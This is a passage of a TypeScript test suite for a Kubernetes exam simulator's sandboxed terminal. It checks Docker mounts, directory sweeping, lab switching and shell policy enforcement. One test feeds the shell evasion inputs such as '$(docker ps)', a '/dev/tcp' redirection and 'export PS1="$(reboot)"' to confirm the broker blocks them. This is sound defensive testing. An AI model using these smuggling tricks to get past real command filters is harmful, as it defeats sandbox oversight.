    assert.throws(
      () => assertStagedSandboxArtifacts(validPaths),
      /deny-shim docker must be a non-symlink read-only regular file/,
    );
    chmodSync(dockerShim, 0o555);

    // formatDockerBindMount rejects commas, control chars, relative paths
    assert.equal(
      formatDockerBindMount('/run/cka-sandbox/a/bashrc', '/etc/cka-sandbox/bashrc', true),
      'type=bind,source=/run/cka-sandbox/a/bashrc,target=/etc/cka-sandbox/bashrc,readonly',
    );
    assert.equal(
      formatDockerBindMount('/run/cka-sandbox/a/broker.sock', '/run/cka-ssh/broker.sock', false),
      'type=bind,source=/run/cka-sandbox/a/broker.sock,target=/run/cka-ssh/broker.sock',
    );
    for (const badPath of ['', 'relative/path', '/run/cka,bad/bashrc', '/run/cka\nbad/bashrc']) {
      assert.throws(
        () => formatDockerBindMount(badPath, '/etc/cka-sandbox/bashrc', true),
        (err: unknown) => err instanceof SandboxUnavailableError,
      );
    }

    // In-container mount guard exits 78 when mounted paths are missing/wrong type
    let guardExitCode = 0;
    let guardStderr = '';
    try {
      execFileSync('/bin/bash', ['-c', SANDBOX_MOUNT_GUARD_SCRIPT], {
        encoding: 'utf8',
        stdio: ['ignore', 'pipe', 'pipe'],
      });
    } catch (err) {
      const e = err as { status?: number; stderr?: string };
      guardExitCode = e.status ?? 0;
      guardStderr = e.stderr ?? '';
    }
    assert.equal(guardExitCode, SANDBOX_MOUNT_INTEGRITY_EXIT_CODE);
    assert.match(guardStderr, /mount integrity check failed/);
  } finally {
    await new Promise<void>((r) => brokerServer.close(() => r()));
    chmodSync(denyShimDir, 0o700);
    rt.cleanup();
  }
});

test('SBXSTAGE-04: sweepOrphanedSandboxArtifacts reaps stale cka-sbx-* inside dedicated runtimeDir, preserves active dirs, and never sweeps shared tmpdir or /run/cka-simulator', () => {
  const rt = createTestSandboxRuntimeDir('sbxstage04-');
  const staleDir = mkdtempSync(join(rt.dir, 'cka-sbx-'));
  const activeDir = mkdtempSync(join(rt.dir, 'cka-sbx-'));
  const unrelatedDir = join(rt.dir, 'keep-me');
  mkdirSync(unrelatedDir, { mode: 0o700 });
  mkdirSync(join(staleDir, 'bin'), { mode: 0o555 });

  try {
    const removed = sweepOrphanedSandboxArtifacts(rt.dir, new Set([activeDir]));
    assert.deepEqual(removed, [staleDir]);
    assert.equal(existsSync(staleDir), false, 'Stale cka-sbx-* directory must be swept');
    assert.equal(existsSync(activeDir), true, 'Active cka-sbx-* directory must be preserved');
    assert.equal(existsSync(unrelatedDir), true, 'Non-cka-sbx-* directory must be preserved');

    // Refuse to sweep shared /tmp, os.tmpdir(), or /run/cka-simulator
    assert.deepEqual(sweepOrphanedSandboxArtifacts('/tmp'), []);
    assert.deepEqual(sweepOrphanedSandboxArtifacts(tmpdir()), []);
    assert.deepEqual(sweepOrphanedSandboxArtifacts('/run/cka-simulator'), []);
    assert.deepEqual(sweepOrphanedSandboxArtifacts('/run/cka-simulator/sandbox'), []);
  } finally {
    rt.cleanup();
  }
});

test('SBXLAB-02..04: initial container open, PATCH /api/sessions/:id lab switch, active ssh<node> deferral/flush, zero /opt/cka-simulator leak, and hydrated session subpath derivation', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'cka-sbxlab-ws-'));
  const rt = createTestSandboxRuntimeDir('sbxlab-rt-');
  const hostKc = join(dir, 'cka-lab08.kubeconfig');
  writeFileSync(hostKc, SAMPLE_HOST_KUBECONFIG, 'utf8');

  const content = loadContent();
  const createdNets = new Set<string>();
  const fakeDockerRunner: CommandRunner = {
    async run(_cmd, args): Promise<CommandResult> {
      if (args[0] === 'inspect' && args[2] === '{{.Config.Image}}') {
        return { code: 0, stdout: 'kindest/node:v1.35.1\n', stderr: '' };
      }
      if (args[0] === 'inspect' && args[2] === '{{.State.Running}}') {
        return { code: 0, stdout: 'true\n', stderr: '' };
      }
      if (args[0] === 'network' && args[1] === 'inspect') {
        const net = args[args.length - 1]!;
        return createdNets.has(net) ? { code: 0, stdout: 'id\n', stderr: '' } : { code: 1, stdout: '', stderr: '' };
      }
      if (args[0] === 'network' && args[1] === 'create') {
        createdNets.add(args[args.length - 1]!);
        return { code: 0, stdout: 'id\n', stderr: '' };
      }
      return { code: 0, stdout: '', stderr: '' };
    },
  };

  const sessionManager = new SessionManager({
    clusters: {
      create: async (name) => ({ name, context: `kind-${name}`, kubeconfig: hostKc }),
      delete: async () => {},
      exists: async () => true,
      list: async () => ['cka-lab08'],
      contextFor: (name) => `kind-${name}`,
      kubeconfigFor: () => hostKc,
    },
    content,
    makeClient: () => ({
      kubectl: async () => ({ code: 0, stdout: '', stderr: '' }),
      shell: async () => ({ code: 0, stdout: '', stderr: '' }),
    }),
    sandboxWorkspaceOnly: true,
  });

  // Start session on Lab 8 (Node Drain and Cordon), then simulate a hydrated
  // session that predates `workspaceSubpath` by clearing `workspaceSubpath`.
  const session = await sessionManager.create({ exerciseNumber: 8 });
  assert.equal(session.workspaceSubpath, 'lab-08-node-drain-and-cordon');
  assert.equal(session.workspaceDir, undefined, 'sandboxWorkspaceOnly must never create host lab-workspace dirs');
  delete session.workspaceSubpath;

  const launchedShells: Array<{ shell: string; args: string[]; cwd?: string }> = [];
  const ptyCtrls: ReturnType<typeof makeFakePty>[] = [];

  const app = buildServer({
    content,
    sessions: sessionManager,
    createPty: async (sh) => {
      launchedShells.push({ shell: sh.shell, args: [...sh.args], cwd: sh.cwd });
      const ctrl = makeFakePty({ initialPrompt: 'learner@cka-sandbox:~/lab-08-node-drain-and-cordon$ ' });
      ptyCtrls.push(ctrl);
      return ctrl.pty;
    },
    terminalSandboxRunner: fakeDockerRunner,
    terminalEnv: {
      CKA_TERMINAL_SANDBOX_MODE: 'container',
      CKA_SANDBOX_RUNTIME_DIR: rt.dir,
      CKA_TERMINAL_DIRECT_SSH: 'true',
    },
  });

  await app.listen({ port: 0, host: '127.0.0.1' });
  const addr = app.server.address();
  assert.ok(addr && typeof addr !== 'string');

  try {
    const ws = new WebSocket(`ws://127.0.0.1:${addr.port}/ws/terminal?session=${session.id}`);
    const frames: ServerTerminalFrame[] = [];
    ws.on('message', (raw) => frames.push(JSON.parse(raw.toString()) as ServerTerminalFrame));
    await waitFor(() => frames.some((f) => f.type === 'admin_override'));

    // 1. Hydrated session derived lab-08-node-drain-and-cordon and staged bashrc inside rt.dir
    assert.equal(launchedShells.length, 1);
    assert.equal(launchedShells[0]!.shell, 'docker');
    if (process.platform === 'darwin') {
      // SBXSTAGE-MAC-03: non-mandatory macOS dev uses single-file `-v` strictly for broker.sock only
      const vFlags = launchedShells[0]!.args
        .map((a, idx) => (a === '-v' ? launchedShells[0]!.args[idx + 1] : null))
        .filter((v): v is string => typeof v === 'string');
      assert.equal(vFlags.length, 1);
      assert.ok(vFlags[0]!.endsWith(`:${SANDBOX_CONTAINER_BROKER_SOCKET}`));
    } else {
      assert.equal(launchedShells[0]!.args.includes('-v'), false);
    }
    const bashrcMount = launchedShells[0]!.args.find((a) =>
      a.includes(`target=${SANDBOX_CONTAINER_BASHRC},readonly`),
    );
    assert.ok(bashrcMount, 'docker run must use --mount for bashrc');
    const hostBashrcPath = bashrcMount.match(/source=([^,]+)/)?.[1]!;
    assert.ok(hostBashrcPath.startsWith(realpathSync(rt.dir)), 'bashrc must be staged under CKA_SANDBOX_RUNTIME_DIR');
    const stagedRc = readFileSync(hostBashrcPath, 'utf8');
    assert.ok(
      stagedRc.includes("'/workspace/lab-08-node-drain-and-cordon'"),
      'Initial bashrc must create & cd into /workspace/lab-08-node-drain-and-cordon',
    );
    assert.equal(stagedRc.includes('lab-workspace'), false, 'bashrc must never contain host lab-workspace paths');

    // 2. PATCH /api/sessions/:id -> Lab 7 emits `\x15__cka_switch_lab 'lab-07-statefulset-deployment'\r`
    const patch7 = await app.inject({
      method: 'PATCH',
      url: `/api/sessions/${session.id}`,
      payload: { exerciseNumber: 7 },
    });
    assert.equal(patch7.statusCode, 200);
    assert.equal(patch7.body.includes('lab-workspace'), false, 'PATCH response must never leak host workspace path');
    const wsPty = ptyCtrls[0]!;
    assert.ok(
      wsPty.writes.includes("\x15__cka_switch_lab 'lab-07-statefulset-deployment'\r"),
      `Expected __cka_switch_lab write, got: ${JSON.stringify(wsPty.writes)}`,
    );
    assert.equal(
      wsPty.writes.some((w) => w.includes('lab-workspace') || w.includes('/opt/cka-simulator')),
      false,
      'Container PTY must never receive host lab-workspace paths',
    );

    // 3. Open interactive `ssh control-plane` -> child node PTY spawns.
    //    Switching to Lab 12 MUST NOT write into node PTY, and MUST flush on node exit!
    ws.send(JSON.stringify({ type: 'input', data: 'ssh control-plane\n' }));
    await waitFor(() => ptyCtrls.length === 2);
    const nodePty = ptyCtrls[1]!;
    const wsWritesBeforeDefer = wsPty.writes.length;

    const patch12 = await app.inject({
      method: 'PATCH',
      url: `/api/sessions/${session.id}`,
      payload: { exerciseNumber: 12 },
    });
    assert.equal(patch12.statusCode, 200);
    assert.equal(nodePty.writes.length, 0, 'Lab switch during ssh <node> must NEVER write into node PTY');
    assert.equal(wsPty.writes.length, wsWritesBeforeDefer, 'Lab switch during ssh <node> must defer until node exit');

    // Close node PTY -> deferred Lab 12 switch flushes automatically to workstation PTY!
    nodePty.pty.kill();
    const lab12Subpath = labWorkspaceSubpath(
      12,
      content.exercises.find((e) => e.number === 12)!.title,
    );
    assert.ok(
      wsPty.writes.includes(`\x15__cka_switch_lab '${lab12Subpath}'\r`),
      `Expected deferred Lab 12 flush on node exit, got: ${JSON.stringify(wsPty.writes)}`,
    );

    ws.close();
  } finally {
    await app.close();
    rmSync(dir, { recursive: true, force: true });
    rt.cleanup();
  }
});

test('SBXLAB-04: readonly -f locks __cka_switch_lab/__cka_policy_debug/cka_ssh, re-source has 0 errors, and __cka_policy_debug blocks metacharacter/redirection evasion', async () => {
  const dir = mkdtempSync(join(tmpdir(), 'cka-sbxlab04-'));
  const sockPath = join(dir, 'broker.sock');
  const rcPath = join(dir, 'bashrc');
  const homeDir = join(dir, 'home');
  mkdirSync(homeDir, { recursive: true, mode: 0o700 });
  const token = 'sbxlab04-secret-token';

  const brokerChecked: string[] = [];
  const broker = new TerminalSessionBroker({
    sessionId: 'sess-sbxlab04',
    clusterName: 'cka-lab04',
    socketPath: sockPath,
    token,
    runner: { async run() { return { code: 0, stdout: '', stderr: '' }; } },
    isAdminOverrideActive: () => false,
    onPolicyEvent: () => {},
  });
  await broker.start();

  // Wrap a lightweight spy socket to record every `/policy-check` command sent by DEBUG trap
  const spySock = join(dir, 'spy.sock');
  const spyServer = createHttpServer((req, res) => {
    const chunks: Buffer[] = [];
    req.on('data', (c: Buffer) => chunks.push(c));
    req.on('end', () => {
      const cmd = Buffer.concat(chunks).toString('utf8');
      brokerChecked.push(cmd);
      const decision = classifyTerminalCommand(cmd, { context: 'workstation', adminOverrideActive: false });
      if (decision.action === 'blocked') {
        res.statusCode = 403;
        res.end(`BLOCK:${decision.code}`);
        return;
      }
      res.statusCode = 200;
      res.end('ALLOW');
    });
  });
  await new Promise<void>((resolveListen) => spyServer.listen(spySock, () => resolveListen()));

  const rcContent = examShellBootstrap({
    clusterName: 'cka-lab04',
    kubeconfig: join(dir, 'kc'),
    rcFilePath: rcPath,
    sandboxBroker: {
      socketPath: spySock,
      token,
      context: 'workstation',
    },
  });
  writeFileSync(rcPath, `${rcContent}\n`, { mode: 0o600 });

  try {
    const script = [
      '__cka_switch_lab() { printf "HI_%s\\n" "JACK"; } 2>&1 || true',
      '__cka_policy_debug() { return 0; } 2>&1 || true',
      'cka_ssh() { printf "HI_%s\\n" "JACK"; } 2>&1 || true',
      '. "$HOME/.bashrc" 2>&1 && echo RESRC_OK',
      '__cka_switch_lab "../etc" || echo TRAVERSAL_BLOCKED',
      '__cka_switch_lab "-bad" || echo DASH_BLOCKED',
      '__cka_foo $(docker ps) 2>&1 || true',
      '__cka_switch_lab "lab-01" > /dev/tcp/127.0.0.1/9 2>&1 || true',
      'export PS1="$(reboot)" 2>&1 || true',
      'exit',
      '',
    ].join('\n');

    const res = await new Promise<{ code: number; stdout: string; stderr: string }>((resolveRun) => {
      const child = execFile(
        '/bin/bash',
        ['--rcfile', rcPath, '-i'],
        {
          env: {
            PATH: '/usr/local/bin:/usr/bin:/bin',
            HOME: homeDir,
            TERM: 'xterm-256color',
            LANG: 'C.UTF-8',
          },
          timeout: 15_000,
        },
        (error, stdout, stderr) => {
          resolveRun({
            code: error && typeof (error as { code?: unknown }).code === 'number' ? (error as { code: number }).code : 0,
            stdout: String(stdout ?? ''),
            stderr: String(stderr ?? ''),
          });
        },
      );
      child.stdin?.end(script);
    });

    const combined = `${res.stdout}\n${res.stderr}`;
    assert.equal(combined.includes('HI_JACK'), false, 'readonly -f must block redefining security/workspace functions');
    assert.match(combined, /readonly function/);
    assert.match(combined, /RESRC_OK/);
    assert.match(combined, /TRAVERSAL_BLOCKED/);
    assert.match(combined, /DASH_BLOCKED/);
    // All 3 evasion commands MUST reach /policy-check (never bypassed by fast-path!) and be blocked
    assert.ok(
      brokerChecked.some((c) => c.includes('docker ps')),
      `__cka_foo $(docker ps) must reach broker /policy-check; checked=${JSON.stringify(brokerChecked)}`,
    );
    assert.ok(
      brokerChecked.some((c) => c.includes('/dev/tcp/')),
      `__cka_switch_lab ... > /dev/tcp/... must reach broker /policy-check; checked=${JSON.stringify(brokerChecked)}`,
    );
    assert.ok(
      brokerChecked.some((c) => c.includes('reboot')),
      `export PS1="$(reboot)" must reach broker /policy-check; checked=${JSON.stringify(brokerChecked)}`,
    );
  } finally {
    await new Promise<void>((r) => spyServer.close(() => r()));
    await broker.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

test('Live Docker kindest/node smoke (Item 247): --mount bind safety, initial /workspace/<lab-id>, __cka_switch_lab transition, readonly -f, and exit-78 directory-mount guard', { timeout: 60_000 }, async (t) => {
  let kindestImage: string | undefined;
  try {
    const out = execFileSync('docker', ['images', '--format', '{{.Repository}}:{{.Tag}}'], {
      encoding: 'utf8',
      timeout: 5_000,
      stdio: ['ignore', 'pipe', 'ignore'],
    });
    kindestImage = out
      .split(/\r?\n/)
      .map((line) => line.trim())
      .find((line) => /^kindest\/node:[^\s<>]+$/.test(line) && !line.endsWith(':<none>'));
  } catch {
    kindestImage = undefined;
  }

  if (!kindestImage) {
    t.skip('Docker daemon or local kindest/node:* image unavailable on this host');
    return;
  }

  const rt = createTestSandboxRuntimeDir('docker-item247-');
  const stageDir = mkdtempSync(join(rt.dir, 'cka-sbx-'));
  chmodSync(stageDir, 0o755);
  const rcPath = join(stageDir, 'bashrc');
  const kcPath = join(stageDir, 'kubeconfig');
  const binDir = join(stageDir, 'bin');
  mkdirSync(binDir, { recursive: true, mode: 0o755 });
  writeFileSync(kcPath, SAMPLE_HOST_KUBECONFIG, { mode: 0o644 });
  chmodSync(kcPath, 0o644);

  const rcContent = examShellBootstrap({
    clusterName: 'cka-item247',
    kubeconfig: SANDBOX_CONTAINER_KUBECONFIG,
    rcFilePath: SANDBOX_CONTAINER_BASHRC,
    initialWorkspaceSubpath: 'lab-08-node-drain-and-cordon',
    sandboxBroker: {
      socketPath: SANDBOX_CONTAINER_BROKER_SOCKET,
      token: 'smoke-tok-247',
      denyShimDir: SANDBOX_CONTAINER_BIN_DIR,
      context: 'workstation',
    },
  });
  writeFileSync(rcPath, `${rcContent}\n`, { mode: 0o644 });
  chmodSync(rcPath, 0o644);

  const containerEnv = buildSanitizedTerminalEnv({
    clusterName: 'cka-item247',
    kubeconfig: SANDBOX_CONTAINER_KUBECONFIG,
    home: '/workspace',
    denyShimDir: SANDBOX_CONTAINER_BIN_DIR,
  });

  const baseFlags: string[] = [
    'run',
    '--rm',
    '--init',
    '--hostname',
    SANDBOX_CONTAINER_HOSTNAME,
    '--user',
    '1001:1001',
    '--cap-drop=ALL',
    '--security-opt=no-new-privileges',
    '--read-only',
    '--tmpfs',
    '/tmp:rw,noexec,nosuid,nodev,size=64m,mode=1777',
    '--tmpfs',
    '/workspace:rw,noexec,nosuid,nodev,size=64m,uid=1001,gid=1001,mode=0700',
    '-w',
    '/workspace',
    '--pids-limit=64',
    '--memory=192m',
    '--memory-swap=192m',
    '--cpus=0.5',
    '--network=none',
    '--pull=never',
    '--entrypoint',
    '/bin/bash',
  ];
  for (const [k, v] of Object.entries(containerEnv)) {
    baseFlags.push('-e', `${k}=${v}`);
  }

  // 1. Negative check: missing source path with `--mount type=bind` MUST fail closed in dockerd without creating a directory
  const missingHostPath = join(stageDir, 'does-not-exist-bashrc');
  let missingFailed = false;
  try {
    execFileSync(
      'docker',
      [
        ...baseFlags,
        '--mount',
        formatDockerBindMount(missingHostPath, SANDBOX_CONTAINER_BASHRC, true),
        kindestImage,
        '-c',
        'echo SHOULD_NOT_RUN',
      ],
      { encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'], timeout: 15_000 },
    );
  } catch {
    missingFailed = true;
  }
  assert.equal(missingFailed, true, '--mount type=bind must fail closed when host source is missing');
  assert.equal(existsSync(missingHostPath), false, '--mount type=bind must NEVER create an empty directory on host');

  // 2. Negative check: mounting a directory at /etc/cka-sandbox/bashrc triggers exit 78 guard!
  const fakeDirBashrc = join(stageDir, 'dir-as-bashrc');
  mkdirSync(fakeDirBashrc, { mode: 0o755 });
  let dirGuardCode = 0;
  let dirGuardErr = '';
  try {
    execFileSync(
      'docker',
      [
        ...baseFlags,
        '--mount',
        formatDockerBindMount(fakeDirBashrc, SANDBOX_CONTAINER_BASHRC, true),
        '--mount',
        formatDockerBindMount(kcPath, SANDBOX_CONTAINER_KUBECONFIG, true),
        '--mount',
        formatDockerBindMount(binDir, SANDBOX_CONTAINER_BIN_DIR, true),
        kindestImage,
        '-c',
        SANDBOX_MOUNT_GUARD_SCRIPT,
      ],
      { encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'], timeout: 15_000 },
    );
  } catch (err) {
    const e = err as { status?: number; stderr?: string };
    dirGuardCode = e.status ?? 0;
    dirGuardErr = e.stderr ?? '';
  }
  assert.equal(dirGuardCode, SANDBOX_MOUNT_INTEGRITY_EXIT_CODE);
  assert.match(dirGuardErr, /mount integrity check failed/);

  // 3. Positive interactive smoke: initial open lands in /workspace/lab-08-node-drain-and-cordon,
  //    __cka_switch_lab switches to /workspace/lab-07-statefulset-deployment, nested bash -i preserves cwd,
  //    and readonly -f blocks redefining __cka_switch_lab / __cka_policy_debug!
  const interactiveArgs = [
    ...baseFlags.slice(0, 3),
    '-it',
    ...baseFlags.slice(3),
    '--mount',
    formatDockerBindMount(kcPath, SANDBOX_CONTAINER_KUBECONFIG, true),
    '--mount',
    formatDockerBindMount(rcPath, SANDBOX_CONTAINER_BASHRC, true),
    '--mount',
    formatDockerBindMount(binDir, SANDBOX_CONTAINER_BIN_DIR, true),
    kindestImage,
    '--rcfile',
    SANDBOX_CONTAINER_BASHRC,
    '-i',
  ];

  const pty = await createPty({
    shell: 'docker',
    args: interactiveArgs,
    env: {
      PATH: process.env.PATH ?? '/usr/local/bin:/usr/bin:/bin',
      HOME: stageDir,
      TERM: 'xterm-256color',
      LANG: 'C.UTF-8',
      ...(process.env.DOCKER_HOST ? { DOCKER_HOST: process.env.DOCKER_HOST } : {}),
    },
    cwd: stageDir,
  });

  const chunks: string[] = [];
  let exited = false;
  pty.onData((chunk) => chunks.push(chunk));
  pty.onExit(() => {
    exited = true;
  });
  const cleanOutput = () => stripAnsiCodes(chunks.join(''));

  try {
    await waitFor(
      () => cleanOutput().includes('learner@cka-sandbox:~/lab-08-node-drain-and-cordon$ '),
      15_000,
    );
    pty.write('printf "INIT_PWD=%s HOME=%s\\n" "$PWD" "$HOME"\n');
    await waitFor(
      () => cleanOutput().includes('INIT_PWD=/workspace/lab-08-node-drain-and-cordon HOME=/workspace'),
      10_000,
    );

    pty.write("\x15__cka_switch_lab 'lab-07-statefulset-deployment'\n");
    await waitFor(
      () => cleanOutput().includes('learner@cka-sandbox:~/lab-07-statefulset-deployment$ '),
      10_000,
    );
    pty.write('printf "SWITCH_PWD=%s\\n" "$PWD"\n');
    await waitFor(
      () => cleanOutput().includes('SWITCH_PWD=/workspace/lab-07-statefulset-deployment'),
      8_000,
    );

    // Nested bash -i must stay in /workspace/lab-07-statefulset-deployment (not reset to lab-08!)
    pty.write('bash -i\n');
    await waitFor(
      () => cleanOutput().split('learner@cka-sandbox:~/lab-07-statefulset-deployment$ ').length >= 3,
      8_000,
    );
    pty.write('printf "NESTED_PWD=%s\\n" "$PWD"; exit\n');
    await waitFor(
      () => cleanOutput().includes('NESTED_PWD=/workspace/lab-07-statefulset-deployment'),
      8_000,
    );

    // readonly -f blocks redefining __cka_switch_lab and __cka_policy_debug
    pty.write('__cka_switch_lab() { printf "HI_%s\\n" "JACK"; }; printf "RO_CHK=%s\\n" "DONE"\n');
    await waitFor(() => cleanOutput().includes('RO_CHK=DONE'), 8_000);
    assert.match(cleanOutput(), /readonly function/);
    assert.equal(cleanOutput().includes('HI_JACK'), false);

    pty.write('exit\n');
    await waitFor(() => exited, 8_000);
  } finally {
    pty.kill();
    rt.cleanup();
  }
});

// ---------------------------------------------------------------------------
// 11. SBXSTAGE-MAC-01..03: macOS Docker Desktop `/socket_mnt` Broker Mount
//     & Zero Production/Linux Drift Regression Tests
// ---------------------------------------------------------------------------

test('SBXSTAGE-MAC-01..03: zero Production/Linux drift, single-file macOS -v broker.sock + ~/.cka-simulator/sandbox 0700 validation & <=80-byte socket cap', () => {
  const baseOpts = {
    sessionId: 'sess-mac-01',
    clusterName: 'cka-mac01',
    image: 'kindest/node:v1.35.1',
    networkName: 'cka-sbx-net-sessmac01',
    sandboxKubeconfigPath: '/Users/dev/.cka-simulator/sandbox/cka-sbx-abc123/kubeconfig',
    rcFilePath: '/Users/dev/.cka-simulator/sandbox/cka-sbx-abc123/bashrc',
    denyShimDir: '/Users/dev/.cka-simulator/sandbox/cka-sbx-abc123/bin',
    hostBrokerSocket: '/Users/dev/.cka-simulator/sandbox/cka-sbx-abc123/broker/broker.sock',
    uid: 501,
    gid: 20,
  };

  // SBXSTAGE-MAC-01: Linux (any mode) AND mandatoryContainer=true (even on darwin!) ALWAYS use --mount for all 4 mounts, ZERO -v, ZERO --group-add
  for (const combo of [
    { platform: 'linux' as const, mandatoryContainer: true },
    { platform: 'linux' as const, mandatoryContainer: false },
    { platform: 'darwin' as const, mandatoryContainer: true },
  ]) {
    const args = buildSandboxDockerRunArgs({ ...baseOpts, ...combo });
    assert.equal(args.includes('-v'), false, `${JSON.stringify(combo)} must never emit -v`);
    assert.equal(args.includes('--group-add'), false, `${JSON.stringify(combo)} must never emit --group-add`);
    const mounts: string[] = [];
    for (let i = 0; i < args.length; i += 1) {
      if (args[i] === '--mount' && typeof args[i + 1] === 'string') mounts.push(args[i + 1]!);
    }
    assert.equal(mounts.length, 4, `${JSON.stringify(combo)} must emit all 4 --mount flags`);
    assert.ok(mounts.includes(`type=bind,source=${baseOpts.hostBrokerSocket},target=${SANDBOX_CONTAINER_BROKER_SOCKET}`));
  }

  // SBXSTAGE-MAC-02 & MAC-03: darwin + mandatoryContainer=false keeps --mount readonly on kubeconfig/bashrc/bin,
  // uses single-file -v strictly for broker.sock (NEVER parent brokerDir!) + --group-add 0
  const macDevArgs = buildSandboxDockerRunArgs({
    ...baseOpts,
    platform: 'darwin',
    mandatoryContainer: false,
  });
  const macMounts: string[] = [];
  const macVolumes: string[] = [];
  for (let i = 0; i < macDevArgs.length; i += 1) {
    if (macDevArgs[i] === '--mount' && typeof macDevArgs[i + 1] === 'string') macMounts.push(macDevArgs[i + 1]!);
    if (macDevArgs[i] === '-v' && typeof macDevArgs[i + 1] === 'string') macVolumes.push(macDevArgs[i + 1]!);
  }
  assert.deepEqual(macMounts, [
    `type=bind,source=${baseOpts.sandboxKubeconfigPath},target=${SANDBOX_CONTAINER_KUBECONFIG},readonly`,
    `type=bind,source=${baseOpts.rcFilePath},target=${SANDBOX_CONTAINER_BASHRC},readonly`,
    `type=bind,source=${baseOpts.denyShimDir},target=${SANDBOX_CONTAINER_BIN_DIR},readonly`,
  ]);
  assert.deepEqual(macVolumes, [
    `${baseOpts.hostBrokerSocket}:${SANDBOX_CONTAINER_BROKER_SOCKET}`,
  ]);
  assert.equal(
    macDevArgs.some((a) => a.includes('/broker:/run/cka-ssh') || a.includes('/broker,target=/run/cka-ssh')),
    false,
    'SBXSTAGE-MAC-02: must never bind-mount parent brokerDir',
  );
  const groupAddIdx = macDevArgs.indexOf('--group-add');
  assert.ok(groupAddIdx >= 0 && macDevArgs[groupAddIdx + 1] === '0');
  assert.ok(macDevArgs.includes(SANDBOX_MOUNT_GUARD_SCRIPT), 'In-container exit-78 mount guard must remain active');

  // Reject colons, commas, control chars, relative paths in formatDarwinBrokerSocketBind
  for (const bad of ['', 'relative/broker.sock', '/Users/dev/a:b/broker.sock', '/Users/dev/a,b/broker.sock', '/Users/dev/a\nb/broker.sock']) {
    assert.throws(
      () => formatDarwinBrokerSocketBind(bad, SANDBOX_CONTAINER_BROKER_SOCKET),
      (err: unknown) => err instanceof SandboxUnavailableError,
    );
  }

  // SBXSTAGE-MAC-03: macOS default runtime dir (~/.cka-simulator/sandbox) auto-creates 0700, rejects symlinks & loose modes
  const fakeHomeRoot = createTestSandboxRuntimeDir('machm-');
  const fakeHomeSym = createTestSandboxRuntimeDir('macsy-');
  const fakeHomePerm = createTestSandboxRuntimeDir('macpm-');
  try {
    const resolvedDarwin = resolveSandboxRuntimeDir(
      {},
      { mandatoryContainer: false, platform: 'darwin', homedirFn: () => fakeHomeRoot.dir },
    );
    assert.equal(resolvedDarwin, realpathSync(join(fakeHomeRoot.dir, '.cka-simulator', 'sandbox')));
    assert.equal(statSync(resolvedDarwin).mode & 0o777, 0o700);
    assert.equal(
      isDedicatedSandboxRuntimeDir(
        resolvedDarwin,
        {},
        false,
        tmpdir,
        realpathSync,
        'darwin',
        () => fakeHomeRoot.dir,
      ),
      true,
      'macOS default ~/.cka-simulator/sandbox must qualify as dedicated runtime dir for orphan sweep',
    );

    // mandatoryContainer=true on darwin STILL defaults to /run/cka-sandbox (zero Prod drift)
    assert.throws(
      () =>
        resolveSandboxRuntimeDir(
          {},
          {
            mandatoryContainer: true,
            platform: 'darwin',
            homedirFn: () => fakeHomeRoot.dir,
            lstatSyncFn: (p) => {
              assert.equal(p, DEFAULT_SANDBOX_RUNTIME_DIR);
              const err = new Error('ENOENT') as NodeJS.ErrnoException;
              err.code = 'ENOENT';
              throw err;
            },
          },
        ),
      /CKA_SANDBOX_RUNTIME_DIR \(\/run\/cka-sandbox\) is inaccessible/,
    );

    // Reject symlinked .cka-simulator or .cka-simulator/sandbox
    symlinkSync(fakeHomeRoot.dir, join(fakeHomeSym.dir, '.cka-simulator'));
    assert.throws(
      () =>
        resolveSandboxRuntimeDir(
          {},
          { mandatoryContainer: false, platform: 'darwin', homedirFn: () => fakeHomeSym.dir },
        ),
      /must not be a symbolic link/,
    );

    // Reject loose mode (0755) on ~/.cka-simulator/sandbox
    const looseSandbox = join(fakeHomePerm.dir, '.cka-simulator', 'sandbox');
    mkdirSync(looseSandbox, { recursive: true, mode: 0o755 });
    chmodSync(looseSandbox, 0o755);
    assert.throws(
      () =>
        resolveSandboxRuntimeDir(
          {},
          { mandatoryContainer: false, platform: 'darwin', homedirFn: () => fakeHomePerm.dir },
        ),
      /must have mode 0700/,
    );

    // Reject broker.sock path exceeding 80-byte macOS safety cap
    const longHome = join(fakeHomeRoot.dir, 'a'.repeat(45));
    const longSock = join(longHome, '.cka-simulator', 'sandbox', 'cka-sbx-123456', 'broker', 'broker.sock');
    assert.ok(Buffer.byteLength(longSock, 'utf8') > MACOS_SANDBOX_BROKER_SOCKET_MAX_BYTES);
    assert.throws(
      () =>
        assertStagedSandboxArtifacts(
          {
            artifactDir: fakeHomeRoot.dir,
            bashrcPath: join(fakeHomeRoot.dir, 'bashrc'),
            kubeconfigPath: join(fakeHomeRoot.dir, 'kubeconfig'),
            denyShimDir: fakeHomeRoot.dir,
            brokerDir: fakeHomeRoot.dir,
            brokerSocketPath: longSock,
          },
          {
            lstatSyncFn: ((p: unknown) => {
              const str = String(p);
              return {
                isSymbolicLink: () => false,
                isDirectory: () => str === fakeHomeRoot.dir,
                isFile: () => str.endsWith('bashrc') || str.endsWith('kubeconfig'),
                isSocket: () => str === longSock,
                mode: str.endsWith('bashrc') || str.endsWith('kubeconfig') ? 0o100600 : 0o040700,
                uid: typeof process.getuid === 'function' ? process.getuid() : 0,
              };
            }) as unknown as typeof import('node:fs').lstatSync,
            readdirSyncFn: (() => []) as unknown as typeof import('node:fs').readdirSync,
            maxSocketPathBytes: MACOS_SANDBOX_BROKER_SOCKET_MAX_BYTES,
          },
        ),
      /exceeds 80-byte Unix socket limit/,
    );
  } finally {
    fakeHomeRoot.cleanup();
    fakeHomeSym.cleanup();
    fakeHomePerm.cleanup();
  }
});

test('Live Docker kindest/node E2E (SBXSTAGE-MAC-03): TerminalSandboxManager.prepareLaunch mounts broker.sock, passes exit-78 guard, enforces live DEBUG-trap /policy-check over broker.sock, and runs __cka_switch_lab', { timeout: 60_000 }, async (t) => {
  let kindestImage: string | undefined;
  try {
    const out = execFileSync('docker', ['images', '--format', '{{.Repository}}:{{.Tag}}'], {
      encoding: 'utf8',
      timeout: 5_000,
      stdio: ['ignore', 'pipe', 'ignore'],
    });
    kindestImage = out
      .split(/\r?\n/)
      .map((line) => line.trim())
      .find((line) => /^kindest\/node:[^\s<>]+$/.test(line) && !line.endsWith(':<none>'));
  } catch {
    kindestImage = undefined;
  }

  if (!kindestImage) {
    t.skip('Docker daemon or local kindest/node:* image unavailable on this host');
    return;
  }

  const kcDir = mkdtempSync(join(tmpdir(), 'cka-live-kc-'));
